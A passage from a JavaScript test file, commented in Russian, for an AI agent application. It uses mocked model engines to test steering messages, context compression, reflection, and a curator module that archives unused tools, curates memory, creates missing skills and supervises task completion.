  assert.ok(steerEv && steerEv.text === 'сфокусируйся на тестах', 'SSE-событие steer отправлено');
  const lastReq = steerRequests[steerRequests.length - 1];
  assert.ok(lastReq.some((m) => m.role === 'user' && String(m.content).includes('сфокусируйся на тестах')), 'модель увидела steer-сообщение');
  assert.ok(steerSession.messages.some((m) => !m.hidden && m.steer && m.content === 'сфокусируйся на тестах'), 'steer сохранён в истории видимым сообщением пользователя');

  // --- forceCompress: ручное сжатие контекста с фокусом ---
  const summaryReqs = [];
  const sumEngine = {
    model: 'mock-sum', contextLength: 100000,
    async chat(opts) {
      summaryReqs.push(JSON.parse(JSON.stringify(opts.messages)));
      return { content: 'Краткое саммари диалога про релиз.', reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
    },
  };
  let tokensRecorded = 0;
  const sumAgent = new Agent({ engine: sumEngine, registry, memory: null, tokenStats: { record() { tokensRecorded++; } } });
  const sumSession = {
    id: 'sess-compact', workspace: dir,
    messages: Array.from({ length: 12 }, (_, i) => ({ role: i % 2 ? 'assistant' : 'user', content: `Сообщение ${i + 1} про релиз`, ts: Date.now() - (12 - i) * 1000 })),
  };
  const cr = await sumAgent.forceCompress(sumSession, { focus: 'сроки релиза' });
  assert.equal(cr.ok, true);
  assert.equal(cr.covered, 8, 'сжаты первые 8 сообщений (12 − 4 оставшихся)');
  assert.equal(cr.kept, 4);
  assert.equal(sumSession.compression.coveredCount, 8);
  assert.equal(sumSession.compression.summary, 'Краткое саммари диалога про релиз.');
  assert.equal(sumSession.compression.focus, 'сроки релиза');
  assert.equal(sumSession.compression.manual, true);
  const sumPrompt = summaryReqs[0][1].content;
  assert.match(sumPrompt, /Фокус сжатия[^\n]*сроки релиза/);
  assert.match(sumPrompt, /Сообщение 1 про релиз/);
  assert.ok(!sumPrompt.includes('Сообщение 12'), 'свежие сообщения не попадают в саммари');
  // повторное сжатие: осталось 4 сообщения, covered=8 → сжимать нечего
  await assert.rejects(() => sumAgent.forceCompress(sumSession, {}), /нечего сжимать/i);
  await assert.rejects(() => sumAgent.forceCompress({ id: 's', messages: [{ role: 'user', content: 'a' }, { role: 'assistant', content: 'b' }] }, {}), /нечего сжимать/i);
});

test('reflection: ручной /refine (full + focus) анализирует весь диалог, а не только последний обмен', async () => {
  const dir = tmp('reflect-refine');
  const memory = new Memory(dir, { getWorkspace: () => dir });
  await memory.init();
  let seenPrompt = '';
  const engine = {
    model: 'mock-refine',
    async chat(opts) {
      seenPrompt = opts.messages[1].content;
      return {
        content: JSON.stringify({
          reflection: 'Договорились об интеграции оплаты через ЮKassa.',
          summary: 'Обсудили оплату: выбрана ЮKassa, срок — пятница.',
          facts: [{ subject: 'Проект', attribute: 'платёжный провайдер', value: 'ЮKassa', tags: ['оплата'], confidence: 0.9 }],
          memories: [], project_notes: [], user_style: [],
        }),
        reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {},
      };
    },
  };
  const reflector = new Reflector({ root: dir, engine, memory, projectNotes: null });
  const now = Date.now();
  const session = {
    id: 'sess-refine', workspace: dir,
    messages: [
      { role: 'user', content: 'Обсудим интеграцию оплаты', ts: now - 9000 },
      { role: 'assistant', content: 'Выбрали ЮKassa, срок пятница', ts: now - 8000 },
      { role: 'user', content: 'Как дела с оплатой?', ts: now - 5000 },
      { role: 'assistant', content: 'Работаю над интеграцией', ts: now - 4000 },
      { role: 'user', content: 'Что по срокам?', ts: now - 2000 },
      { role: 'assistant', content: 'Срок — пятница', ts: now - 1000 },
    ],
  };
  const res = await reflector.reflect(session, { full: true, focus: 'интеграция оплаты' });
  assert.equal(res.error, null);
  assert.match(seenPrompt, /Фрагмент диалога/, 'полный режим использует фрагмент диалога');
  assert.match(seenPrompt, /Выбрали ЮKassa/, 'в промпт попали ранние сообщения, а не только последний обмен');
  assert.match(seenPrompt, /интеграция оплаты/, 'фокус пользователя передан в промпт');
  assert.ok(res.savedFacts.some((f) => f.attribute === 'платёжный провайдер' && f.value === 'ЮKassa'), 'факт сохранён');
  assert.ok(res.summary && res.summary.id, 'саммари сохранено');
  const sums = memory.listSummaries({ level: 'turn', sessionId: 'sess-refine', limit: 5 });
  assert.ok(sums.some((s) => String(s.content || '').includes('ЮKassa')));
  memory.close();
});

/* ---------------- Куратор (v1.9): конфиг, инвентарь/архив, память, создание недостающего, супервизор, планировщик ---------------- */

const fakeCuratorEngine = (reply, onCall = null) => ({
  model: 'mock-curator',
  async chat(opts) {
    if (onCall) onCall(opts);
    const r = typeof reply === 'function' ? await reply(opts) : reply;
    return { content: typeof r === 'string' ? r : JSON.stringify(r), reasoning: '', tool_calls: [], finish_reason: 'stop', timing: {} };
  },
});

test('curator: конфиг по умолчанию, нормализация, вердикт супервизора и форматирование', () => {
  const def = normalizeCuratorConfig({});
  assert.equal(def.enabled, false);
  assert.equal(def.intervalMin, 1440, 'по умолчанию раз в сутки');
  assert.equal(def.archiveAfterDays, 10, 'по умолчанию архив через 10 дней');
  assert.equal(def.memory, true);
  assert.equal(def.createMissing, true);
  assert.equal(def.sessionEnabled, false, 'участие в сессии по умолчанию выключено');
  assert.equal(def.sessionVisible, true);
  assert.equal(def.systemPrompt, '', 'дополнительный системный промпт по умолчанию пуст');
  const on = normalizeCuratorConfig({ enabled: true, intervalMin: 30, archiveAfterDays: 14, memory: false, createMissing: false, sessionEnabled: true, sessionVisible: false, systemPrompt: '  Учитывай проекты по учёбе  ' });
  assert.equal(on.enabled, true);
  assert.equal(on.intervalMin, 30);
  assert.equal(on.archiveAfterDays, 14);
  assert.equal(on.memory, false);
  assert.equal(on.createMissing, false);
  assert.equal(on.sessionEnabled, true);
  assert.equal(on.sessionVisible, false);
  assert.equal(on.systemPrompt, 'Учитывай проекты по учёбе', 'дополнительный системный промпт сохраняется с обрезкой пробелов');
  // границы
  assert.equal(normalizeCuratorConfig({ intervalMin: 0, archiveAfterDays: 0 }).intervalMin, 1);
  assert.equal(normalizeCuratorConfig({ intervalMin: 999999 }).intervalMin, 10080);
  assert.equal(normalizeCuratorConfig({ archiveAfterDays: 1000 }).archiveAfterDays, 365);
  assert.equal(normalizeCuratorConfig({ systemPrompt: 'x'.repeat(9000) }).systemPrompt.length, 8000, 'промпт ограничен 8000 символами');
  assert.equal(normalizeCuratorConfig({ systemPrompt: 123 }).systemPrompt, '', 'не строка игнорируется');

  // вердикты супервизора
  assert.deepEqual(normalizeSupervisorVerdict({ verdict: 'done', comment: 'ок' }), { verdict: 'done', force: false, comment: 'ок', hint: '' });
  const inc = normalizeSupervisorVerdict({ verdict: 'incomplete', comment: 'Не доделал', hint: 'Запусти тесты' });
  assert.equal(inc.verdict, 'incomplete');
  assert.equal(inc.force, true, 'incomplete по умолчанию заставляет продолжить');
  assert.equal(normalizeSupervisorVerdict({ verdict: 'failed', force: false, comment: 'x' }).force, false, 'force:false уважается');
  const bad = normalizeSupervisorVerdict(null);
  assert.equal(bad.verdict, 'done');
  assert.equal(bad.force, false);
  assert.ok(bad.error);
  assert.equal(normalizeSupervisorVerdict({ verdict: 'unknown' }).verdict, 'done');

  const msgDone = formatCuratorMessage({ verdict: 'done', comment: 'Всё готово', hint: '' });
  assert.match(msgDone, /Куратор: задача выполнена/);
  assert.match(msgDone, /Всё готово/);
  const msgInc = formatCuratorMessage(inc, { force: true, botName: 'Бот-помощник' });
  assert.match(msgInc, /Куратор \(проверялся Бот-помощник\): задача выглядит незавершённой/);
  assert.match(msgInc, /Не доделал/);
  assert.match(msgInc, /Подсказка: Запусти тесты/);
  assert.match(msgInc, /Продолжаю выполнение/);
  const fp = buildCuratorForcePrompt(inc);
  assert.match(fp, /Куратор-супервизор: задача ещё не завершена/);
  assert.match(fp, /Не доделал/);
  assert.match(fp, /Запусти тесты/);
  assert.match(summarizeReport({ archived: { tools: ['a'], skills: [] }, memory: { notesRemoved: 1, merged: 2, retracted: 1, topics: 3 }, missing: { createdSkills: [{}], createdTools: [] } }), /архив: инструментов 1, навыков 0/);
});

test('usage: lastUsed инструментов и навыков сохраняется и переживает перезагрузку', async () => {
  const root = tmp('usage-curator');
  const u = new UsageTracker(root);
  await u.init();
  u.record('calc', {});
  u.recordSkill('demo_skill');
  await u.flush();
  assert.ok(u.toolLastUsed('calc') > 0);
  assert.ok(u.skillLastUsed('demo_skill') > 0);
  assert.equal(u.skillLastUsed('unknown'), 0);
  const raw = JSON.parse(fs.readFileSync(path.join(root, 'data', 'tool-usage.json'), 'utf8'));
  assert.ok(raw.lastUsed.calc > 0);
  assert.ok(raw.skills.demo_skill.lastUsed > 0);
  assert.equal(raw.skills.demo_skill.count, 1);
  const u2 = new UsageTracker(root);
  await u2.init();
  assert.equal(u2.toolLastUsed('calc'), raw.lastUsed.calc);
  assert.equal(u2.skillLastUsed('demo_skill'), raw.skills.demo_skill.lastUsed);
  // record() не падает, если data без lastUsed (обратная совместимость)
  u2.data = { calls: {}, patterns: [] };
  u2.record('read_file', {});
  assert.ok(u2.toolLastUsed('read_file') > 0);
});

test('curator: инвентаризация, архивация неиспользуемых инструментов и навыков, инструменты archive_list/archive_restore', async () => {
  const root = tmp('curator-archive');
  fs.mkdirSync(path.join(root, 'tools'), { recursive: true });
  fs.mkdirSync(path.join(root, 'skills'), { recursive: true });
  const memory = new Memory(root, { getWorkspace: () => root });
  await memory.init();
  const skillStore = new SkillStore(root);
  await skillStore.init();
  const toolSrc = (name, desc) => `module.exports = {\n  name: '${name}',\n  description: '${desc}',\n  parameters: { type: 'object', properties: {}, required: [] },\n  async execute(args, ctx) { return '${name} ok'; },\n};\n`;
  fs.writeFileSync(path.join(root, 'tools', 'old_tool.js'), toolSrc('old_tool', 'Старый инструмент'), 'utf8');
  fs.writeFileSync(path.join(root, 'tools', 'fresh_tool.js'), toolSrc('fresh_tool', 'Свежий инструмент'), 'utf8');
  fs.writeFileSync(path.join(root, 'tools', 'used_tool.js'), toolSrc('used_tool', 'Недавно использованный'), 'utf8');
  // Python-инструмент (если Python доступен) — куратор тоже должен уметь его архивировать и восстанавливать
  fs.writeFileSync(path.join(root, 'tools', 'old_py.py'),
    '# FERSTAGENT-TOOL: {"name":"old_py","description":"Старый Python-инструмент","parameters":{"type":"object","properties":{},"required":[]}}\n' +
    'import sys\ndef execute(args):\n    return "old_py python ok"\nif __name__ == "__main__":\n    print(execute({}))\n', 'utf8');
  // Инструмент плагина: не создан агентом напрямую — куратор не должен его архивировать
  fs.mkdirSync(path.join(root, 'plugins', 'demo'), { recursive: true });
  fs.writeFileSync(path.join(root, 'plugins', 'demo', 'plugin.json'), JSON.stringify({ name: 'Demo', slug: 'demo', version: '1.0.0', enabled: true, tools: ['plugin_tool.js'] }), 'utf8');
  fs.writeFileSync(path.join(root, 'plugins', 'demo', 'plugin_tool.js'), toolSrc('plugin_tool', 'Инструмент плагина'), 'utf8');
  await skillStore.write({ name: 'old_skill', description: 'Старый навык', body: '## Шаги\n1. Раз\n2. Два' });
  await skillStore.write({ name: 'fresh_skill', description: 'Свежий навык', body: '## Шаги\n1. Раз\n2. Два' });
  await skillStore.write({ name: 'code-review', description: 'Штатный навык-имитация', body: '## Шаги\n1. Ревью' }); // shipped name

  const registry = new ToolRegistry({ root, memory, skillStore });
  await registry.init();
  const usage = new UsageTracker(root);
  await usage.init();
  usage.record('used_tool', {});
  usage.recordSkill('fresh_skill');
  const settings = { curator: { enabled: true, intervalMin: 60, archiveAfterDays: 10, memory: false, createMissing: false } };
  const curator = new Curator({
    root, appRoot: root, engine: fakeCuratorEngine('{}'), registry, memory, skillStore, usage,
    getSettings: () => settings,
  });
  await curator.init();
  registry.curator = curator;
  assert.ok(registry.tools.has('archive_list') && registry.tools.has('archive_restore'), 'инструменты архива зарегистрированы');
  assert.ok(SHIPPED_SKILLS.has('code-review'));

  const now = Date.now();
  const DAY = 86400000;
  await curator.scanInventory(now);
  assert.ok(curator.state.inventory.tools.old_tool, 'old_tool в инвентаре');
  assert.ok(!curator.state.inventory.tools.plugin_tool, 'инструмент плагина не попадает в инвентарь куратора');
  assert.ok(registry.tools.has('plugin_tool'), 'инструмент плагина загружен из plugins/demo/tools');
  const hasPy = registry.tools.has('old_py');
  if (hasPy) assert.ok(curator.state.inventory.tools.old_py, 'old_py в инвентаре');
  assert.ok(curator.state.inventory.skills.old_skill, 'old_skill в инвентаре');
  assert.ok(!curator.state.inventory.skills['code-review'], 'штатные навыки не попадают в инвентарь');
  // состариваем записи: old_tool/old_skill созданы 30 дней назад и не использовались; fresh_tool — 2 дня назад;
  // used_tool — создан давно, но использован только что; fresh_skill — использован недавно
  curator.state.inventory.tools.old_tool.createdAt = now - 30 * DAY;
  curator.state.inventory.tools.old_tool.lastUsedAt = 0;
  if (hasPy) { curator.state.inventory.tools.old_py.createdAt = now - 30 * DAY; curator.state.inventory.tools.old_py.lastUsedAt = 0; }
  curator.state.inventory.tools.fresh_tool.createdAt = now - 2 * DAY;
  curator.state.inventory.tools.used_tool.createdAt = now - 30 * DAY;
  curator.state.inventory.skills.old_skill.createdAt = now - 30 * DAY;
  curator.state.inventory.skills.old_skill.lastUsedAt = 0;
  curator.state.inventory.skills.fresh_skill.createdAt = now - 30 * DAY;

  const report = await curator.archiveStale({ now, archiveAfterDays: 10 });
  assert.deepEqual(report.tools.map((t) => t.name).sort(), (hasPy ? ['old_py', 'old_tool'] : ['old_tool']).sort(), 'архивируется только давно неиспользуемый (включая Python)');
  assert.deepEqual(report.skills.map((s) => s.name), ['old_skill']);
  assert.ok(!fs.existsSync(path.join(root, 'tools', 'old_tool.js')), 'файл инструмента перенесён');
  assert.ok(fs.existsSync(path.join(root, 'tools', '.archive', 'old_tool.js')), 'файл в tools/.archive');
  if (hasPy) {
    assert.ok(!fs.existsSync(path.join(root, 'tools', 'old_py.py')) && fs.existsSync(path.join(root, 'tools', '.archive', 'old_py.py')), 'Python-инструмент перенесён в архив');
    assert.equal(registry.tools.has('old_py'), false, 'архивный Python-инструмент убран из реестра');
  }
  assert.ok(fs.existsSync(path.join(root, 'tools', 'fresh_tool.js')) && fs.existsSync(path.join(root, 'tools', 'used_tool.js')));
  assert.ok(fs.existsSync(path.join(root, 'plugins', 'demo', 'plugin_tool.js')), 'файл плагина на месте');
  assert.equal(registry.tools.has('plugin_tool'), true, 'инструмент плагина не архивирован');
  assert.ok(fs.existsSync(path.join(root, 'skills', 'fresh_skill.md')));
  assert.ok(fs.existsSync(path.join(root, 'skills', 'code-review.md')), 'штатный навык не архивирован');
  assert.equal(registry.tools.has('old_tool'), false, 'архивный инструмент убран из реестра');
  assert.equal(registry.tools.has('fresh_tool'), true);
  assert.equal(skillStore.skills.has('old_skill'), false, 'архивный навык убран из индекса');
  assert.equal(skillStore.skills.has('fresh_skill'), true);
  assert.ok(!curator.state.inventory.tools.old_tool && !curator.state.inventory.skills.old_skill);
  const arch = curator.listArchive();
  assert.equal(arch.tools.length, hasPy ? 2 : 1);
  assert.equal(arch.skills.length, 1);
  if (hasPy) assert.ok(arch.tools.some((t) => t.name === 'old_py' && t.lang === 'python'));

  // инструмент archive_list доступен агенту
  const listed = await registry.execute('archive_list', '{}');
  assert.equal(listed.ok, true);
  assert.match(listed.result, /old_tool/);
  assert.match(listed.result, /old_skill/);
  assert.match(listed.result, /archive_restore/);

  // восстановление инструмента через tool (archive_restore)
  const restoredTool = await registry.execute('archive_restore', JSON.stringify({ name: 'old_tool', kind: 'tool' }));
  assert.equal(restoredTool.ok, true, restoredTool.error || '');
  assert.match(restoredTool.result, /Восстановлен инструмент «old_tool»/);
  assert.equal(registry.tools.has('old_tool'), true, 'инструмент снова активен');
  assert.ok(fs.existsSync(path.join(root, 'tools', 'old_tool.js')));
  assert.equal(curator.listArchive().tools.length, hasPy ? 1 : 0, 'в архиве остался только Python-инструмент (если доступен)');
  if (hasPy) assert.equal(curator.listArchive().tools[0].name, 'old_py');
  const call = await registry.execute('old_tool', '{}');
  assert.equal(call.ok, true);
  assert.equal(call.result, 'old_tool ok');
  assert.ok(curator.state.inventory.tools.old_tool && curator.state.inventory.tools.old_tool.lastUsedAt >= now, 'восстановление считается активностью');
  if (hasPy) {
    const pyRestored = await registry.execute('archive_restore', JSON.stringify({ name: 'old_py' })); // kind не указан → all
    assert.equal(pyRestored.ok, true, pyRestored.error || '');
    assert.ok(fs.existsSync(path.join(root, 'tools', 'old_py.py')), 'Python-инструмент возвращён из архива');
    assert.equal(registry.tools.has('old_py'), true);
    const pyCall = await registry.execute('old_py', '{}');
    assert.equal(pyCall.ok, true, pyCall.error || '');
    assert.equal(pyCall.result, 'old_py python ok');
    assert.equal(curator.listArchive().tools.length, 0, 'архив инструментов пуст после восстановления обоих');
  }

  // восстановление навыка
  const restoredSkill = await curator.restoreFromArchive({ name: 'old_skill', kind: 'skill', now });
  assert.equal(restoredSkill.ok, true);
  assert.equal(skillStore.skills.has('old_skill'), true);
  assert.ok(fs.existsSync(path.join(root, 'skills', 'old_skill.md')));
  assert.equal(curator.listArchive().skills.length, 0);

  // только что восстановленное не архивируется повторно
  const again = await curator.archiveStale({ now: now + 5000, archiveAfterDays: 10 });
  assert.equal(again.tools.length, 0);
  assert.equal(again.skills.length, 0);
  await assert.rejects(() => curator.restoreFromArchive({ name: 'nope' }), /В архиве нет/);
  memory.close();
});

test('curator: память — резервная копия, дедупликация заметок, темы, слияние и защита фактов', async () => {
  const root = tmp('curator-memory');
  const memory = new Memory(root, { getWorkspace: () => root });
  await memory.init();
  const noteText = [
    '# Долговременная память',
    '',
    '## 2026-01-01 · теги: проект',
    'Проект INFINITY-AGENT использует SQLite FTS5 для поиска по памяти и HRR для ассоциаций.',
    '',
    '## 2026-01-02 · теги: проект',
    'Проект INFINITY-AGENT использует SQLite FTS5 для поиска по памяти и HRR для ассоциаций.',
    '',
    '## 2026-01-03 · теги: релиз',
    'Релиз назначен на пятницу, сборку нужно проверить в четверг вечером.',
    '',
  ].join('\n');
  fs.writeFileSync(path.join(root, 'data', 'memory', 'MEMORY.md'), noteText, 'utf8');

  const fLang = memory.upsertFact({ subject: 'Пользователь', attribute: 'любимый_язык', value: 'Python', tags: ['предпочтения'] }).fact;
  const fDup = memory.upsertFact({ subject: 'Пользователь', attribute: 'язык_программирования', value: 'Python', tags: ['предпочтения'] }).fact;
  const fProtected = memory.upsertFact({ subject: 'Пользователь', attribute: 'важное_правило', value: 'Не удалять данные', tags: ['важно'] }).fact;
  const fOld = memory.upsertFact({ subject: 'Проект', attribute: 'старый_план', value: 'Перейти на MongoDB', tags: ['план'] }).fact;
  memory.upsertFact({ subject: 'Проект', attribute: 'БД', value: 'SQLite', tags: ['стек'] });

  let memoryPrompt = '';
  let memorySystem = '';
  let mode = 'curate';
  const engine = fakeCuratorEngine((opts) => {
    memorySystem = String(opts.messages[0].content || '');
    memoryPrompt = String(opts.messages[1].content || '');
    if (mode === 'bad') return 'это не json';
    return {
      topics: [{ key: 'demo', title: 'Стек проекта', content: 'INFINITY-AGENT: SQLite FTS5 + HRR; релиз в пятницу.' }],
      merge_facts: [{
        subject: 'Проект', attribute: 'БД', value: 'SQLite FTS5', tags: ['стек'], confidence: 0.95,
        reason: 'уточнение после перехода на FTS5', retract_ids: [fDup.id, fProtected.id],
      }],
      retract_facts: [{ id: fOld.id, reason: 'план устарел, остаёмся на SQLite' }, { id: fProtected.id, reason: 'дубликат' }],
    };
  });
  const curator = new Curator({
    root, appRoot: root, engine, registry: null, memory, skillStore: null, usage: null,
    getSettings: () => ({ curator: { ...normalizeCuratorConfig({}), memory: true, createMissing: false, systemPrompt: 'CURATOR_EXTRA_MEM: сохраняй ссылки на файлы проекта' } }),
  });
  await curator.init();
  const now = Date.now();
  const rep = await curator.curateMemory({ now });
  assert.ok(memorySystem.includes('архитектор памяти'), 'промпт куратора памяти');
  assert.match(memorySystem, /CURATOR_EXTRA_MEM: сохраняй ссылки на файлы проекта/, 'доп. системный промпт в задаче памяти');
  assert.match(memoryPrompt, /#id|Пользователь|SQLite/);
  assert.ok(rep.backup && fs.existsSync(path.join(root, rep.backup)), 'резервная копия памяти создана');
  const backup = JSON.parse(fs.readFileSync(path.join(root, rep.backup), 'utf8'));
  assert.ok(Array.isArray(backup.facts) && backup.facts.length >= 5, 'в бэкапе все факты');
  assert.ok(backup.notes && String(backup.notes['MEMORY.md'] || '').includes('2026-01-02'), 'в бэкапе исходные заметки');
  assert.equal(rep.notesRemoved, 1, 'удалён один точный дубль заметки');
  const noteAfter = fs.readFileSync(path.join(root, 'data', 'memory', 'MEMORY.md'), 'utf8');
  assert.equal((noteAfter.match(/SQLite FTS5 для поиска по памяти/g) || []).length, 1, 'дубль остался в одном экземпляре');
  assert.match(noteAfter, /Релиз назначен на пятницу/);
  assert.equal(rep.topics, 1);
  assert.equal(rep.merged, 1);
  assert.equal(rep.retracted, 2, 'отозваны дубликат и устаревший факт (защищённый пропущен)');
  const topics = memory.listSummaries({ level: 'topic', limit: 5 });
  assert.ok(topics.some((t) => t.key === 'topic:demo' && t.source === 'curator' && /SQLite FTS5/.test(t.content)));
  const bd = memory.listFacts({ subject: 'Проект', attribute: 'БД' });
  assert.equal(bd.length, 1);
  assert.equal(bd[0].value, 'SQLite FTS5', 'объединённый факт активен');
  const hist = memory.factHistory('Проект', 'БД');
  assert.ok(hist.some((f) => f.value === 'SQLite' && f.status === 'superseded'), 'прежняя версия сохранена в истории');
  assert.equal(memory.getFact(fDup.id).status, 'retracted', 'дубликат отозван, но не удалён');
  assert.equal(memory.getFact(fOld.id).status, 'retracted');
  assert.equal(memory.getFact(fProtected.id).status, 'active', 'защищённый факт не отозван');
  assert.equal(memory.getFact(fLang.id).status, 'active');

  // ошибка модели не роняет куратора: бэкап и дедупликация работают, ошибка фиксируется
  mode = 'bad';
  const rep2 = await curator.curateMemory({ now: now + 1000 });
  assert.ok(rep2.error && /JSON/i.test(rep2.error), 'ошибка разбора JSON зафиксирована');
  assert.ok(fs.existsSync(path.join(root, rep2.backup)));
  memory.close();
});

test('curator: анализ пробелов — создание навыка и инструмента, пропуск дублей/некорректных', async () => {
  const root = tmp('curator-missing');
  fs.mkdirSync(path.join(root, 'tools'), { recursive: true });
  fs.mkdirSync(path.join(root, 'skills'), { recursive: true });
  fs.mkdirSync(path.join(root, 'data', 'sessions'), { recursive: true });
  fs.writeFileSync(path.join(root, 'data', 'sessions', 's1.json'), JSON.stringify({
    id: 's1', title: 'Проверка курса BTC', updatedAt: Date.now() - 1000,
    messages: [
      { role: 'user', content: 'Проверяй курс биткоина каждый день и строй график', ts: Date.now() - 3000 },
      { role: 'assistant', content: 'Готово: курс проверен вручную, график построен.', ts: Date.now() - 2500, toolCalls: [{ name: 'run_command', ok: true }, { name: 'run_command', ok: false }] },
    ],
  }), 'utf8');
  const memory = new Memory(root, { getWorkspace: () => root });
  await memory.init();
  const skillStore = new SkillStore(root);
  await skillStore.init();
  const registry = new ToolRegistry({ root, memory, skillStore });
  await registry.init();
  const usage = new UsageTracker(root);
  await usage.init();
  usage.data.patterns.push({ command: 'python btc_check.py', tokens: ['python', 'btc_check.py'], count: 4, examples: [], lastUsed: Date.now() });
  const settings = { curator: { ...normalizeCuratorConfig({}), memory: false, createMissing: true, systemPrompt: 'CURATOR_EXTRA_MISSING: фокус на автоматизацию' } };
  let seenSystem = '';
  let seenPrompt = '';
  let reply = null;
  const engine = fakeCuratorEngine(() => reply, (opts) => { seenPrompt = String(opts.messages[1].content || ''); seenSystem = String(opts.messages[0].content || ''); });
  const curator = new Curator({ root, appRoot: root, engine, registry, memory, skillStore, usage, getSettings: () => settings });
  await curator.init();
  registry.curator = curator;
  reply = {
    missing: [
      { kind: 'skill', name: 'btc_daily_check', description: 'Ежедневная проверка курса BTC', keywords: ['btc', 'курс'], body: '## Шаги\n1. Запросить курс BTC\n2. Сравнить с прошлым днём\n3. Записать изменение', why: 'повторяется ежедневно' },
      {
        kind: 'tool', name: 'btc_chart_demo', description: 'Строит график курса BTC', why: 'нужен переиспользуемый инструмент',
        parameters: { type: 'object', properties: { days: { type: 'number' } }, required: [] },
        code: "module.exports = { name: 'btc_chart_demo', description: 'Строит график курса BTC', parameters: { type: 'object', properties: {}, required: [] }, async execute(args, ctx) { return 'chart ok'; } };",
      },
    ],
  };
  const now = Date.now();
  const rep = await curator.createMissing({ now });
  assert.equal(rep.error, null);
  assert.match(seenPrompt, /Проверяй курс биткоина/);
  assert.match(seenPrompt, /python btc_check\.py/);
  assert.match(seenSystem, /аналитик пробелов/);
  assert.match(seenSystem, /CURATOR_EXTRA_MISSING: фокус на автоматизацию/, 'доп. системный промпт в анализе пробелов');
  assert.equal(rep.createdSkills.length, 1);
  assert.equal(rep.createdSkills[0].name, 'btc_daily_check');
  assert.ok(skillStore.skills.has('btc_daily_check'), 'навык создан и проиндексирован');
  assert.ok(fs.existsSync(path.join(root, 'skills', 'btc_daily_check.md')));
  assert.equal(rep.createdTools.length, 1);
  assert.equal(rep.createdTools[0].name, 'btc_chart_demo');
  assert.ok(registry.tools.has('btc_chart_demo'), 'инструмент создан и зарегистрирован');
  const out = await registry.execute('btc_chart_demo', '{}');
  assert.equal(out.ok, true);
  assert.equal(out.result, 'chart ok');
  assert.ok(curator.state.inventory.skills.btc_daily_check && curator.state.inventory.tools.btc_chart_demo, 'созданное учтено в инвентаре');

  // повторный проход: существующий навык и существующий инструмент отклоняются с понятной причиной
  reply = {
    missing: [
      { kind: 'skill', name: 'btc_daily_check', description: 'Дубль', body: '## Шаги\n1. Что-то достаточно длинное для проверки' },
      { kind: 'tool', name: 'btc_chart_demo', description: 'Дубль', code: 'module.exports = {}' },
    ],
  };
  const rep2 = await curator.createMissing({ now: now + 1000 });
  assert.equal(rep2.createdSkills.length + rep2.createdTools.length, 0);
  assert.equal(rep2.skipped.length, 2);
  assert.match(rep2.skipped[0].error, /уже существует/);
  // некорректный код инструмента не попадает в tools/
  reply = { missing: [{ kind: 'tool', name: 'broken_tool', description: 'Сломанный', code: 'module.exports = { name: "broken_tool", description: "x" };' }] };
  const rep3 = await curator.createMissing({ now: now + 2000 });
  assert.equal(rep3.createdTools.length, 0);
  assert.equal(rep3.skipped.length, 1);
  assert.ok(!fs.existsSync(path.join(root, 'tools', 'broken_tool.js')));
  memory.close();
});

test('curator: супервизор сессии — разбор вердикта, промпт и ошибка движка', async () => {
  const root = tmp('curator-supervisor');
  let seenSystem = '';
  let seenUser = '';
  let mode = 'incomplete';
  const engine = fakeCuratorEngine((opts) => {
    seenSystem = String(opts.messages[0].content || '');
    seenUser = String(opts.messages[1].content || '');
    if (mode === 'error') throw new Error('движок недоступен');
    if (mode === 'garbage') return 'не json';
    return { verdict: 'incomplete', force: true, comment: 'Не доделал отчёт', hint: 'Запусти тесты и приложи вывод' };
  });
  const curator = new Curator({ root, appRoot: root, engine, registry: null, memory: null, skillStore: null, usage: null, getSettings: () => ({ curator: { systemPrompt: 'CURATOR_EXTRA_SUPER: проверяй факты в отчёте' } }) });
  const v = await curator.reviewTurn({
    taskText: 'Сделай отчёт и запусти тесты', replyText: 'Начал делать, сейчас доделаю...', botName: 'Бот-ревьюер',
    transcriptText: 'Пользователь: Сделай отчёт и запусти тесты\nАссистент: Начал делать...',
    toolsSummary: 'run_command×1 (ошибок: 1)', attempt: 0,
  });
  assert.match(seenSystem, /куратор-супервизор/);
  assert.match(seenSystem, /CURATOR_EXTRA_SUPER: проверяй факты в отчёте/, 'доп. системный промпт в супервизоре');
  assert.match(seenUser, /Сделай отчёт и запусти тесты/);
  assert.match(seenUser, /Начал делать/);
  assert.match(seenUser, /Бот-ревьюер/);
  assert.match(seenUser, /run_command×1 \(ошибок: 1\)/);
  assert.equal(v.verdict, 'incomplete');
  assert.equal(v.force, true);
  assert.equal(v.comment, 'Не доделал отчёт');
  assert.equal(v.hint, 'Запусти тесты и приложи вывод');
  mode = 'garbage';
  const g = await curator.reviewTurn({ taskText: 'x', replyText: 'y' });
  assert.equal(g.verdict, 'done');
  assert.equal(g.force, false);
  assert.ok(g.error);
  mode = 'error';
  const e = await curator.reviewTurn({ taskText: 'x', replyText: 'y' });
  assert.equal(e.skipped, true);
  assert.equal(e.force, false);
});

test('curator: планировщик — isDue/onSettingsChange/runIfDue, сохранение состояния и сводка', async () => {
  const root = tmp('curator-schedule');
  fs.mkdirSync(path.join(root, 'data'), { recursive: true });
  const settings = { curator: { ...normalizeCuratorConfig({}), enabled: false, intervalMin: 60, memory: false, createMissing: false } };
  const curator = new Curator({ root, appRoot: root, engine: fakeCuratorEngine('{}'), registry: null, memory: null, skillStore: null, usage: null, getSettings: () => settings });
  await curator.init();
  const t0 = 1_800_000_000_000;
  curator.onSettingsChange({ ...settings.curator, enabled: false }, { ...settings.curator, enabled: true }, t0);
  settings.curator.enabled = true;
  assert.equal(curator.isDue(t0 + 59 * 60000), false, 'до интервала не запускается');
  assert.equal(curator.isDue(t0 + 60 * 60000), true, 'через интервал — пора');
  assert.equal(await curator.runIfDue({ now: t0 + 59 * 60000 }), null);
  const rep = await curator.runIfDue({ now: t0 + 60 * 60000 });
  assert.ok(rep && rep.ok === true, 'плановый запуск выполнен');
  assert.equal(rep.trigger, 'schedule');
  assert.equal(curator.state.lastRunAt, t0 + 60 * 60000);
  assert.ok(rep.finishedAt === t0 + 60 * 60000);
  assert.match(summarizeReport(rep), /архив: инструментов 0, навыков 0/);
  assert.equal(curator.isDue(t0 + 119 * 60000), false);
  assert.equal(curator.isDue(t0 + 120 * 60000), true);
  assert.equal(await curator.runIfDue({ now: t0 + 100 * 60000 }), null, 'повторно раньше интервала не запускается');
  assert.equal(curator.nextRunAt(), t0 + 120 * 60000);
  // состояние сохранилось на диск и переживает перезапуск
  const saved = JSON.parse(fs.readFileSync(path.join(root, 'data', 'curator.json'), 'utf8'));
  assert.equal(saved.lastRunAt, t0 + 60 * 60000);
